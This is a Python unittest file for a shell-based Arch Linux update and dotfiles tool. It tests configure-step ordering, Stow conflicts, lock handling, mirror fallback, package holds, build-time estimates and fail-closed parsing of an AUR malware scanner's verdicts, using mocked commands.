        live = self.home / '.config/niri/dms'
        live.mkdir(parents=True)
        names = ('alttab', 'binds', 'cursor', 'layout', 'windowrules', 'wpblur', 'colors')
        for name in names:
            (source / (name + '.kdl')).write_text('repo ' + name)
            (live / (name + '.kdl')).write_text('old live')
        r = self.shell('''
CONFIGURE_PROMPTED=true
CONFIGURE_ITEMS='dms-import — import'   # bootstrap maps the old dotfiles-import ID first
deploy_dotfiles() { echo BAD_STOW; }
phase_configure
''')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertNotIn('BAD_STOW', r.stdout)
        self.assertFalse(Path(self.env['CALLS']).exists())
        for name in names:   # DMS regenerates three of them: those stay as they are
            want = 'old live' if name in ('alttab', 'layout', 'wpblur') else 'repo ' + name
            self.assertEqual((live / (name + '.kdl')).read_text(), want)

    def test_combined_dotfiles_and_repos_follow_dependency_order(self):
        r = self.shell("""
CONFIGURE_PROMPTED=true
CONFIGURE_ITEMS=$'repos\nssh-key\nservices\ndotfiles\nstow-symlinks\ndms-import\nexport'
export_live_settings() { echo SAVE; }
deploy_dotfiles() { echo LINK; }
dms_import() { echo DMS; }
enable_services() { echo SERVICES; }
setup_ssh_key() { echo SSH; }
prepare_projects() { echo REPOS; }
phase_configure
""")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(r.stdout.splitlines(), ["SAVE", "LINK", "DMS", "SERVICES", "SSH", "REPOS"])

    def test_stow_selection_does_not_import_dms(self):
        r = self.shell('''
CONFIGURE_PROMPTED=true
CONFIGURE_ITEMS='stow-symlinks — deploy'
deploy_dotfiles() { echo DEPLOYED; }
dms_import() { echo BAD_DMS_IMPORT; }
phase_configure
''')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn('DEPLOYED', r.stdout)
        self.assertNotIn('BAD_DMS_IMPORT', r.stdout)

    def test_import_aliases_run_once_after_stow(self):
        r = self.shell('''
CONFIGURE_PROMPTED=true
CONFIGURE_ITEMS=$'dotfiles-import — import\\nstow-symlinks — deploy\\ndms-import — dms'
deploy_dotfiles() { echo STOWED; }
dms_import() { echo DMS_COPIED; }
phase_configure
''')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(r.stdout.count('DMS_COPIED'), 1)
        self.assertLess(r.stdout.index('STOWED'), r.stdout.index('DMS_COPIED'))


class SafetyChecks(FixtureCase):
    # Preservation checks, not regressions claimed to fail pre-fix.
    def test_successful_install_and_cleanup(self):
        repo = self.fixture_repo()
        (repo / '.install-scripts.list').write_text('true | true\n')
        r = self.shell('''
sudo() { return 0; }
run_install_scripts
clean_caches
print_recap
''')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn('done: true | true', r.stdout)
        self.assertIn('space cleaned up', r.stdout)

    def test_cleanup_empties_claude_skills_trash_only(self):
        skills = self.home / ".claude/skills"
        (skills / ".trash/123/old").mkdir(parents=True)
        (skills / ".trash/123/old/SKILL.md").write_text("x")
        (skills / "kept").mkdir()
        r = self.shell('unset CLAUDE_CONFIG_DIR\nsudo() { return 0; }\nclean_caches\nprint_recap')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertFalse((skills / ".trash").exists())
        self.assertTrue((skills / "kept").is_dir())

    def test_leftover_folders_go_only_on_yes(self):
        rows = []
        for n in ("yes", "no", "enter", "late"):
            (self.home / ".config" / n).mkdir(parents=True)
            rows.append(f"{self.home}/.config/{n}\t1\t{n}, removed 2026-12-01")
        (self.home / "target").mkdir()
        (self.home / ".config/link").symlink_to(self.home / "target")
        rows += [f"{self.home}/.config/link\t1\tx", "/etc\t1\tx", f"{self.home}/\t1\tx"]
        (self.root / "rows").write_text("\n".join(rows) + "\n")
        body = f"""_py() {{ cat "{self.root}/rows"; }}
_ask() {{ echo "ASK $1"; FIX_REPLY=""; case $1 in *config/yes*) FIX_REPLY=y ;; *config/no*) FIX_REPLY=n ;; *late*) _ASK_GONE=true ;; esac; }}
"""
        r = self.shell(body + "_ask_leftovers")   # no terminal: never asks
        self.assertNotIn("ASK", r.stdout)
        self.assertTrue((self.home / ".config/yes").is_dir())
        r = self.shell(body + "_can_ask() { :; }; _ask_leftovers")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(r.stdout.count("ASK"), 4, r.stdout)
        self.assertEqual({p.name for p in (self.home / ".config").iterdir()}, {"no", "enter", "late", "link"})
        self.assertTrue((self.home / "target").is_dir())

    def test_lock_precedes_log_rotation_and_releases(self):
        state = self.home / ".state/dots"
        state.mkdir(parents=True)
        log = state / "sysup.log"
        log.write_text("original log")
        (self.home / "Projects/dots").mkdir(parents=True, exist_ok=True)
        with (state / "sysup.lock").open("w") as lock:
            fcntl.flock(lock, fcntl.LOCK_EX | fcntl.LOCK_NB)
            r = self.cli("--actions", "launchers")
            self.assertNotEqual(r.returncode, 0)
            self.assertIn("already running", r.stderr)
            self.assertEqual(log.read_text(), "original log")
            self.assertFalse((state / "sysup.log.1").exists())
        r = self.cli("--actions", "launchers")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual((state / "sysup.log.1").read_text(), "original log")

    def test_lock_wait_runs_after_the_other_sysup_finishes(self):
        state = self.home / ".state/dots"
        state.mkdir(parents=True)
        (self.home / "Projects/dots").mkdir(parents=True, exist_ok=True)
        lock = (state / "sysup.lock").open("w")
        fcntl.flock(lock, fcntl.LOCK_EX | fcntl.LOCK_NB)
        threading.Timer(1, lock.close).start()
        self.env["SYSUP_LOCK_WAIT"] = "8"
        r = self.cli("--actions", "launchers")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("waiting up to", r.stdout + r.stderr)

    # Children that outlive a run must not hold the lock: an orphaned `sleep 60`
    # from the sudo loop blocked the next menu run for up to a minute.
    FD_DUMP = 'for f in /proc/$$/fd/*; do readlink "$f"; done >> "$CALLS.fds"\n'

    def assert_lock_dropped(self):
        fds = Path(self.env["CALLS"] + ".fds").read_text()
        self.assertTrue(fds)
        self.assertNotIn("sysup.lock", fds)

    def test_log_tee_does_not_hold_lock(self):
        (self.home / "Projects/dots").mkdir(parents=True, exist_ok=True)
        self.mock("tee", self.FD_DUMP + 'exec /usr/bin/tee "$@"')
        r = self.cli("--actions", "launchers")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assert_lock_dropped()

    def test_sudo_keepalive_does_not_hold_lock(self):
        self.mock("sleep", self.FD_DUMP + 'kill "$PPID"')
        r = self.shell('exec {_LOCK_FD}>"$HOME/sysup.lock"\n( _sudo_keepalive "$$" ) || true')
        self.assert_lock_dropped()

    def test_stow_23_conflict_format(self):
        # Ubuntu (CI) ships Stow 2.3, which words the conflict line differently.
        repo = self.fixture_repo()
        self.assertTrue((repo / "sample/config file").exists())
        out = ("WARNING! stowing sample would cause conflicts:\n"
               "  * existing target is neither a link nor a directory: config file\n"
               "All operations aborted.\n")
        self.mock("stow", "printf '%s' " + shlex.quote(out) + "; exit 1")
        r = self.shell('cd "$DOTS_DIR"\n_adopt_backup -t "$HOME" sample')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        copies = [p.read_text() for p in (self.home / ".state").rglob("*") if p.is_file()]
        self.assertIn("live original", copies)
        self.assertIn("repo original", copies)

    @unittest.skipUnless(Path("/usr/bin/stow").exists(), "installed Stow unavailable")
    def test_installed_stow_conflict_format(self):
        repo = self.fixture_repo()
        # The real Stow is only allowed to simulate against temporary fixtures.
        r = subprocess.run(["/usr/bin/stow", "-n", "-d", str(repo), "-t",
                            str(self.home), "sample"], env=self.env,
                           text=True, capture_output=True, timeout=10,
                              stdin=subprocess.DEVNULL)
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.mock("stow", "printf '%s' " + shlex.quote(r.stdout + r.stderr) + "; exit 1")
        r = self.shell('cd "$DOTS_DIR"\n_adopt_backup -t "$HOME" sample')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        copies = [p.read_text() for p in (self.home / ".state").rglob("*") if p.is_file()]
        self.assertIn("live original", copies)
        self.assertIn("repo original", copies)

    def test_read_only_entry_points(self):
        self.fixture_repo()
        for args in (("--help",),):
            with self.subTest(args=args):
                before = {str(p.relative_to(self.home)): p.read_bytes()
                          for p in self.home.rglob("*") if p.is_file()}
                self.mock("stow", '[[ " $* " == *" -n "* ]] || { echo BAD >> "$CALLS"; exit 98; }')
                r = self.cli(*args)
                self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
                after = {str(p.relative_to(self.home)): p.read_bytes()
                         for p in self.home.rglob("*") if p.is_file()}
                self.assertEqual(before, after)
                self.assertFalse((self.home / ".state").exists())
                self.assertFalse(Path(self.env["CALLS"]).exists())

    def test_audit_action_membership(self):
        r = self.shell('''
for action in "${!AUDIT_ACTIONS[@]}"; do
    SKIP_PHASES='sources audit dotfiles'
    _enable_audit_action "$action"
    [[ " $SKIP_PHASES " != *" audit "* ]]
    [[ " $SKIP_PHASES " == *" sources "* ]]
    var=${AUDIT_ACTIONS[$action]}
    [[ ${!var} == true ]]
done
''')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)

    def test_scanner_verdicts(self):
        (self.home / ".local/share/aur-malware-check").mkdir(parents=True)
        for verdict, rc, message in ((0, 0, "attack scan): clean"), (0, 7, "inconsistent"),
                                      (1, 1, "INCOMPLETE"), (2, 2, "INFECTION"),
                                      (3, 3, "scanner reported an error")):
            with self.subTest(verdict=verdict, rc=rc):
                body = '_update_malware_defs() { :; }\n'
                body += f'''python() {{ echo '{{"exit_code":{verdict},"warnings":[]}}'; return {rc}; }}\n'''
                r = self.shell(body + 'check_aur_malware')
                self.assertEqual(r.returncode == 0, verdict == 0 and rc == 0)
                self.assertIn(message, r.stdout + r.stderr)


class SystemdFalsePositiveTests(FixtureCase):
    """aur_check's Restart=always+RestartSec=30 heuristic hits a repo package's unit."""

    def run_hit(self, *, link=True, foreign=False, altered=False, others=0):
        (self.home / ".local/share/aur-malware-check").mkdir(parents=True, exist_ok=True)
        for name in ("realpath", "grep"):
            if not (self.bin / name).exists():
                (self.bin / name).symlink_to(Path("/usr/bin") / name)
        units = self.root / "usr/lib/systemd/system"
        units.mkdir(parents=True, exist_ok=True)
        unit = units / "exampled.service"
        unit.write_text("[Service]\nRestart=always\nRestartSec=30\n")
        wants = self.root / "etc/systemd/system/multi-user.target.wants"
        wants.mkdir(parents=True, exist_ok=True)
        hit = wants / "exampled.service"
        hit.unlink(missing_ok=True)
        if link:
            hit.symlink_to(unit)
        else:
            hit.write_text(unit.read_text())
        self.mock("pacman", "\n".join([
            'case "$1" in',
            '  -Qoq) echo examplepkg ;;',
            f'  -Qmq) exit {0 if foreign else 1} ;;',
            f'  -Qkk) {"echo \"warning: examplepkg: " + str(unit) + " (Modification time mismatch)\"" if altered else "echo \"examplepkg: 425 total files, 0 altered files\""} ;;',
            'esac']))
        result = json.dumps({"exit_code": 2, "warnings": [], "infected_found": 1 + others,
                             "systemd_hits": [str(hit)], "current_packages": ["evil"] if others else []})
        self.env["SYSUP_UNIT_ROOT"] = str(self.root / "usr/lib/systemd")
        body = "_update_malware_defs() { :; }\npython() { printf '%s' " + shlex.quote(result) + "; return 2; }\ncheck_aur_malware"
        return self.shell(body)

    def test_packaged_unaltered_unit_link_is_clean(self):
        r = self.run_hit()
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("clean (packaged unit(s) matching the restart pattern: exampled.service)", r.stdout)

    def test_anything_else_still_aborts(self):
        for kw in ({"link": False}, {"foreign": True}, {"altered": True}, {"others": 1}):
            with self.subTest(**kw):
                r = self.run_hit(**kw)
                self.assertNotEqual(r.returncode, 0, r.stdout)
                self.assertIn("POSSIBLE INFECTION", r.stdout + r.stderr)


class ScannerJsonTests(FixtureCase):
    """The jq parser must fail closed: any odd shape is 'unreadable', never clean."""

    def verdict(self, json_text):
        (self.home / ".local/share/aur-malware-check").mkdir(parents=True, exist_ok=True)
        body = "_update_malware_defs() { :; }\npython() { printf '%s' " + shlex.quote(json_text) + "; }\ncheck_aur_malware"
        return self.shell(body)

    def test_odd_shapes_never_pass(self):
        for text in ('{"exit_code":"0","warnings":[]}', '{"exit_code":true,"warnings":[]}',
                     '{"exit_code":0.5,"warnings":[]}', '{"warnings":[]}', '[0]', 'not json',
                     '{"exit_code":0,"warnings":{"a":{"kind":"x"}}}'):
            with self.subTest(text=text):
                r = self.verdict(text)
                self.assertNotEqual(r.returncode, 0, r.stdout)
                self.assertNotIn("attack scan): clean", r.stdout)

    def test_warning_kinds_listed(self):
        r = self.verdict('{"exit_code":1,"warnings":[{"kind":"log","detail":"missing"},{"kind":""}]}')
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("?, log", r.stdout + r.stderr)
        self.assertIn("- log: missing", r.stdout + r.stderr)


class UpgradeFailureReportingTests(FixtureCase):
    """A failed paru -Syuu must name the cause in the end-of-run recap."""

    def test_recap_names_failed_aur_package(self):
        self.mock("paru", "\n".join([
            'echo "resolving dependencies..."',
            "echo \"error: failed to download sources for 'unsloth-0.1.808.beta-1': \"",
            'echo "error: packages failed to build: unsloth-0.1.808.beta-1"',
            "exit 1",
        ]))
        r = self.shell('_syuu || true\n'
                       '_record "full-upgrade" fail "$SYUU_FAIL_DETAIL"\n'
                       'print_recap || true')
        self.assertIn("AUR build failed: unsloth-0.1.808.beta-1", r.stdout + r.stderr)

    def test_detail_survives_untrusted_key_retry(self):
        # The retry used to run unlogged, so its failure reported nothing.
        self.mock("paru", "\n".join([
            'if [[ -f "$CALLS.tried" ]]; then',
            '  echo "error: packages failed to build: somepkg-2"',
            "else",
            '  : > "$CALLS.tried"',
            '  echo "error: foo: signature from X is unknown trust"',
            "fi",
            "exit 1",
        ]))
        r = self.shell('_fix_untrusted_keys() { return 0; }\n'
                       '_syuu || true\n'
                       'echo "DETAIL=$SYUU_FAIL_DETAIL"')
        self.assertIn("DETAIL=AUR build failed: somepkg-2", r.stdout)

    def test_falls_back_to_last_error_line(self):
        self.mock("paru", 'echo "error: failed to synchronize all databases"\nexit 1')
        r = self.shell('_syuu || true\necho "DETAIL=$SYUU_FAIL_DETAIL"')
        self.assertIn("DETAIL=failed to synchronize all databases", r.stdout)

    def test_failing_mirror_dropped_and_retried(self):
        # mirror5 served an HTML 404 for a .sig: pacman aborts, not falls through.
        self.mock("sudo", '"$@"')
        self.mock("paru", "\n".join([
            'if [[ -f "$CALLS.tried" ]]; then echo "ok"; exit 0; fi',
            ': > "$CALLS.tried"',
            "echo \"error: failed retrieving file 'hiprt-3.2.0-1.pkg.tar.zst.sig' from mirror5.krfoss.org : Maximum file size exceeded\"",
            "echo \"error: failed retrieving file 'x.sig' from solo.example : Not Found\"",
            "echo 'error: failed to commit transaction (failed to retrieve some files)'",
            "exit 1",
        ]))
        v3, solo = self.root / "v3-mirrorlist", self.root / "solo-mirrorlist"
        v3.write_text("Server = https://mirror5.krfoss.org/cachyos/repo/$arch_v3/$repo\n"
                      "Server = https://mirror.krfoss.org/cachyos/repo/$arch_v3/$repo\n")
        solo.write_text("Server = https://solo.example/$repo\n")
        r = self.shell(f'_mirrorlists() {{ printf "%s\\n" "{v3}" "{solo}"; }}\n_syuu')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(v3.read_text(),
                         "#Server = https://mirror5.krfoss.org/cachyos/repo/$arch_v3/$repo\n"
                         "Server = https://mirror.krfoss.org/cachyos/repo/$arch_v3/$repo\n")
        # Never comment out a list's last Server.
        self.assertEqual(solo.read_text(), "Server = https://solo.example/$repo\n")
        self.assertIn("dropped failing mirror(s) from the mirrorlists: mirror5.krfoss.org", r.stdout)

    def test_mirror_with_a_mismatched_database_dropped_and_retried(self):
        # mirror5 had a new cachyos.db.sig beside the old cachyos.db (2026-12-26): three failed upgrades in a row.
        fail = "\n".join([
            'if [[ -f "$CALLS.tried" ]]; then echo ok; exit 0; fi',
            ': > "$CALLS.tried"',
            "echo 'error: cachyos-v3: signature from \"CachyOS <admin@cachyos.org>\" is invalid'",
            "echo 'error: somepkg: signature from \"X <x@y>\" is invalid'",
            "echo 'error: failed to synchronize all databases (unexpected error)'",
            "exit 1",
        ])
        self.mock("sudo", '[[ "$1" != env ]] || shift 2\n"$@"')
        self.mock("paru", fail)
        self.mock("pacman", fail)
        self.mock("pacman-conf", '[[ " $* " == *" --repo=cachyos-v3 "* ]] || exit 1\n'
                                 'echo https://bad.example/x86_64_v3/cachyos-v3\necho https://good.example/x86_64_v3/cachyos-v3')
        v3 = self.root / "v3-mirrorlist"
        for call in ("_syuu", "_syy"):
            with self.subTest(call):
                for tried in self.root.rglob("*.tried"):
                    tried.unlink()
                v3.write_text("Server = https://bad.example/$arch_v3/$repo\nServer = https://good.example/$arch_v3/$repo\n")
                r = self.shell(f'_mirrorlists() {{ echo "{v3}"; }}\n{call}')
                self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
                self.assertEqual(v3.read_text(), "#Server = https://bad.example/$arch_v3/$repo\n"
                                                 "Server = https://good.example/$arch_v3/$repo\n")

    def test_breaking_downgrade_retried_without_downgrades(self):
        # cachyos-v3 kept pcre2 10.49 while core-v3 + multilib moved to 10.50 (2026-12-15):
        # -Syuu downgraded it and broke lib32-pcre2, which failed the whole upgrade.
        self.mock("paru", "\n".join([
            'echo "paru $*" >> "$CALLS"',
            '[[ " $* " == *" -Syu "* ]] && { echo "there is nothing to do"; exit 0; }',
            'echo "warning: pcre2: downgrading from version 10.50-1.1 to version 10.49-2"',
            'echo "error: failed to prepare transaction (could not satisfy dependencies)"',
            "echo \":: installing pcre2 (10.49-2) breaks dependency 'pcre2=10.50' required by lib32-pcre2\"",
            "exit 1",
        ]))
        r = self.shell("_syuu")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        calls = Path(self.env["CALLS"]).read_text().splitlines()
        self.assertEqual([c.split()[1] for c in calls if c.startswith("paru ")], ["-Syuu", "-Syu"])
        self.assertIn("kept pcre2: a repo only has an older version", r.stdout)
        r = self.shell('_syuu; echo "N=${#WARNINGS[@]}"')   # handled: no warning
        self.assertIn("N=0", r.stdout, r.stderr)

    def test_successful_upgrade_leaves_no_detail(self):
        self.mock("paru", 'echo "there is nothing to do"\nexit 0')
        r = self.shell('_syuu\necho "DETAIL=[$SYUU_FAIL_DETAIL]"')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("DETAIL=[]", r.stdout)


class BuildTimeEstimateTests(FixtureCase):
    """Past makepkg spans drive the pre-upgrade AUR time estimate."""

    def times(self):
        return (self.home / ".state/dots/build-times.tsv").read_text()

    def write_times(self, text):
        state = self.home / ".state/dots"
        state.mkdir(parents=True, exist_ok=True)
        (state / "build-times.tsv").write_text(text)

    def test_upgrade_records_first_making_to_finished_span(self):
        self.mock("paru", "\n".join([
            'echo "==> Making package: foo 1-1 (Sun Oct 18 14:00:00 2026)"',
            'echo "==> Making package: foo 1-1 (Sun Oct 18 14:00:05 2026)"',
            'echo "==> Finished making: foo 1-1 (Sun Oct 18 14:06:00 2026)"',
            'echo "==> Making package: bar 2-1 (Sun Oct 18 14:06:10 2026)"',
            'echo "==> Finished making: bar 2-1 (Sun Oct 18 14:07:10 2026)"',
            'echo "==> Making package: broken 1-1 (Sun Oct 18 14:08:00 2026)"',
            'echo "error: packages failed to build: broken-1-1"',
            "exit 1",
        ]))
        r = self.shell('_syuu || true')
        self.assertEqual(self.times(), "aur:bar\t60\naur:foo\t360\n", r.stdout + r.stderr)
        # Rerun replaces, never duplicates.
        self.mock("paru", "\n".join([
            'echo "==> Making package: foo 1-2 (Sun Oct 18 15:00:00 2026)"',
            'echo "==> Finished making: foo 1-2 (Sun Oct 18 15:02:00 2026)"',
        ]))
        self.shell('_syuu')
        self.assertEqual(self.times(), "aur:bar\t60\naur:foo\t120\n")

    def test_estimate_sums_history_skips_holds_and_names_unknown(self):
        self.plan("paru-hold.list", "held\n")
        self.write_times("aur:foo\t360\naur:bar\t60\naur:held\t9999\n@pacman-per-pkg\t3\n")
        self.mock("paru", 'printf "foo 1 -> 2\nbar 1 -> 2\nnew 0 -> 1\nheld 1 -> 2\n"')
        r = self.shell('_estimate_aur_builds')
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("3 AUR builds pending — est. ~7 min:\n        foo 6 min  bar 1 min  new (no history)\n",
                      r.stdout)

    def test_record_time_merges_and_sorts(self):
        self.write_times("aur:zed\t5\n@pacman-per-pkg\t9\n")
        r = self.shell('_record_time @pacman-per-pkg 4; _record_time @flatpak-per-pkg 12')
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(self.times(), "@flatpak-per-pkg\t12\n@pacman-per-pkg\t4\naur:zed\t5\n")

    def test_package_install_records_per_package_time(self):
        self.plan("pkgs.list", "one\ntwo\n")
        self.mock("pacman", "exit 0")
        self.mock("paru", "exit 0")
        r = self.shell('_install_list "$SYSUP_PLAN_DIR/pkgs.list"')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertRegex(self.times(), r"^@pacman-per-pkg\t[1-9][0-9]*\n$")

    def test_estimate_silent_when_nothing_pending(self):
        self.mock("paru", "exit 1")
        r = self.shell('_estimate_aur_builds')
        self.assertEqual((r.returncode, r.stdout), (0, ""), r.stderr)


class FingerprintTests(FixtureCase):
    def test_no_reader_deletes_nothing(self):
        self.mock("fprintd-list", 'echo "No devices available"')
        self.mock("fprintd-delete", 'echo DELETE >> "$CALLS"')
        self.mock("fprintd-enroll", 'echo ENROLL >> "$CALLS"')
        r = self.shell('INTERACTIVE=true; delete_fingerprint; reset_fingerprint; echo "FAILED=$_FAILED"')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("FAILED=0", r.stdout)
        self.assertFalse(Path(self.env["CALLS"]).exists())


class SyyRecoveryTests(FixtureCase):
    """The mirrors-step database sync must recover from an untrusted repo key."""

    def setUp(self):
        super().setUp()
        (self.bin / "env").symlink_to("/usr/bin/env")   # sudo env LC_ALL=C pacman -Syy

    def test_retries_after_trusting_key(self):
        self.mock("sudo", '"$@"')
        self.mock("pacman", "\n".join([
            'printf "%s\\n" "$*" >> "$CALLS"',
            'if [[ ! -f "$CALLS.tried" ]]; then',
            '  : > "$CALLS.tried"',
            '  echo "error: sublime-text: signature from \\"Sublime HQ\\" is unknown trust"',
            "  exit 1",
            "fi",
        ]))
        r = self.shell('_fix_untrusted_keys() { echo "FIX:$1" | grep -q sublime-text; }\n_syy')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(Path(self.env["CALLS"]).read_text().splitlines(), ["-Syy", "-Syy"])

    def test_other_failures_propagate_without_retry(self):
        self.mock("sudo", '"$@"')
        self.mock("pacman", 'printf "%s\\n" "$*" >> "$CALLS"; echo "error: network"; exit 1')
        r = self.shell('_syy')
        self.assertNotEqual(r.returncode, 0)
        self.assertEqual(Path(self.env["CALLS"]).read_text().splitlines(), ["-Syy"])


class HoldTests(FixtureCase):
    def holds(self, content="vectorcraft-bin\n"):
        return self.plan("paru-hold.list", content)

    def calls(self):
        return Path(self.env["CALLS"]).read_text().splitlines()

    def test_upgrade_holds_on_first_attempt_and_retry(self):
        self.holds("# review manually\n\nvectorcraft-bin\nother-held\n")
        self.mock("paru", '''
printf '%s\\n' "$*" >> "$CALLS"
if [[ ! -f "$CALLS.tried" ]]; then
    touch_marker="$CALLS.tried"
    : > "$touch_marker"
    echo 'error: foo: signature from X is unknown trust'
    exit 1
fi
''')
        r = self.shell('_fix_untrusted_keys() { return 0; }\n_syuu')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(self.calls(),
                         ["-Syuu --noconfirm --ignore vectorcraft-bin,other-held"] * 2)

    def test_empty_and_missing_holds_preserve_upgrade_argv(self):
        self.mock("paru", 'printf "%s\\n" "$*" >> "$CALLS"')
        path = self.holds()
        r = self.shell('_syuu')
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(self.calls(), ["-Syuu --noconfirm --ignore vectorcraft-bin"])
        for content in ("# no holds\n\n", None):
            with self.subTest(content=content):
                if content is None:
                    path.unlink()
                else:
                    path.write_text(content)
                Path(self.env["CALLS"]).unlink()
                r = self.shell('_syuu')
                self.assertEqual(r.returncode, 0, r.stderr)
                self.assertEqual(self.calls(), ["-Syuu --noconfirm"])

    def test_pins_are_held_from_upgrade_then_synced_from_their_repo(self):
        self.holds()
        self.plan("paru-pin.list", "# swap\nextra/go\nbad-entry\n")
        self.mock("paru", 'printf "%s\\n" "paru $*" >> "$CALLS"')
        self.mock("sudo", 'printf "%s\\n" "sudo $*" >> "$CALLS"')
        stubs = "".join(f"{n}() {{ :; }}\n" for n in (
            "_remove_conflicts", "_demote_packages", "_check_disk_space", "_review_aur_updates",
            "_estimate_aur_builds", "_restart_changed_units", "_unit_versions", "_pacman_verbose_lists", "_pacman_download_timeout", "_ensure_locales", "_etc_files", "_fake_joysticks_off", "_remove_orphans", "_devel_db"))
        r = self.shell(stubs + '_upgrade_system Upgrading; printf "%s\\n" "${WARNINGS[@]}"')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(self.calls(), ["paru -Syuu --noconfirm --ignore vectorcraft-bin,go",
                                        "sudo pacman -S --needed --noconfirm extra/go"])
        self.assertIn("pin 'bad-entry' is not repo/name", r.stdout)

    def test_rebuild_filters_holds_and_avoids_empty_install(self):
        self.holds()
        self.mock("checkrebuild", "printf 'foreign\\tvectorcraft-bin\\nforeign\\tsafe-pkg\\n'")
        self.mock("paru", 'printf "%s\\n" "$*" >> "$CALLS"')
        r = self.shell('AUDIT_REBUILD=true\ncheck_rebuilds')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(self.calls(), ["-S --rebuild --noconfirm safe-pkg"])
        Path(self.env["CALLS"]).unlink()
        self.mock("checkrebuild", "printf 'foreign\\tvectorcraft-bin\\n'")
        r = self.shell('AUDIT_REBUILD=true\ncheck_rebuilds')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertFalse(Path(self.env["CALLS"]).exists())

    def test_python_rebuild_filters_holds(self):
        self.holds()
        python_root = self.root / "python-libs"
        (python_root / "python3.1").mkdir(parents=True)
        self.env["PYTHON_ROOT"] = str(python_root)
        self.mock("python3", 'echo 3.2')
        self.mock("pacman", "printf 'vectorcraft-bin\\nsafe-pkg\\n'")
        self.mock("paru", 'printf "%s\\n" "$*" >> "$CALLS"')
        r = self.shell(r'''
# Redirect the directory scan into a temporary filesystem fixture.
fn=$(declare -f check_python_rebuilds)
eval "${fn//\/usr\/lib/$PYTHON_ROOT}"
AUDIT_REBUILD=true
check_python_rebuilds
''')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(self.calls(), ["-S --rebuild --noconfirm safe-pkg"])

    def audit_body(self):
        return '''
check_foreign_orphans() { :; }
check_unused_apps() { :; }
check_app_scores() { :; }
check_flatpak_orphans() { :; }
check_rebuilds() { :; }
check_python_rebuilds() { :; }
check_pacnew() { :; }
check_modified_configs() { :; }
check_dms_owner() { :; }
check_logins() { :; }
check_firmware() { :; }
check_aur_malware() { :; }
check_aur_health() { :; }
check_pacman_db() { :; }
check_secureboot_certs() { :; }
check_cpu_vulns() { :; }
check_package_files() { :; }
check_failed_units() { :; }
check_disk_health() { :; }
phase_audit
echo RECAP_START
print_recap
'''

    def test_audit_warning_reaches_recap_and_empty_query_is_safe(self):
        self.holds()
        self.mock("paru", '''
printf '%s\\n' "$*" >> "$CALLS"
[[ "$*" == '-Qua' ]] || exit 97
echo 'vectorcraft-bin 0.9.0-1 -> 0.9.1-1'
echo 'safe-pkg 1-1 -> 2-1'
''')
        r = self.shell(self.audit_body())
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        detail = ('held package has update: vectorcraft-bin 0.9.0-1 -> 0.9.1-1 '
                  '(review: paru -Gp vectorcraft-bin; upgrade: paru -S vectorcraft-bin)')
        self.assertIn(detail, r.stdout.split("RECAP_START")[1])
        self.assertNotIn("held package has update: safe-pkg", r.stdout)
        self.mock("paru", 'printf "%s\\n" "$*" >> "$CALLS"; exit 1')
        r = self.shell(self.audit_body())
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertNotIn("held package has update", r.stdout)
        self.holds().unlink()
        Path(self.env["CALLS"]).unlink()
        r = self.shell(self.audit_body())
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertFalse(Path(self.env["CALLS"]).exists())

    def test_first_install_kept(self):
        self.holds()
        self.plan("packages.list", "vectorcraft-bin\n")
        self.mock("pacman", 'exit 0')
        self.mock("paru", 'printf "%s\\n" "$*" >> "$CALLS"')
        r = self.shell('_install_list "$SYSUP_PLAN_DIR/packages.list"')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(self.calls(), ["-S --needed --noconfirm --useask --ask=4 vectorcraft-bin"])


class FollowupReviewTests(FixtureCase):
    def repo(self):
        repo = self.home / "Projects/dots"
        repo.mkdir(parents=True, exist_ok=True)
        return repo

    def test_missing_list_and_failed_index_do_not_install(self):
        repo = self.repo()
        self.mock("pacman", "exit 0")
        r = self.shell('_install_list "$DOTS_DIR/missing.list"')
        self.assertNotEqual(r.returncode, 0)
        (repo / "packages.list").write_text("wanted\n")
        self.mock("pacman", "exit 19")
        r = self.shell('if _install_list "$DOTS_DIR/packages.list"; then echo BAD; fi; echo "READY:$_PKG_INDEX_READY"')
        self.assertNotIn("BAD", r.stdout)
        self.assertIn("READY:false", r.stdout)
        self.assertFalse(Path(self.env["CALLS"]).exists())

    def test_retry_requeries_partial_install(self):
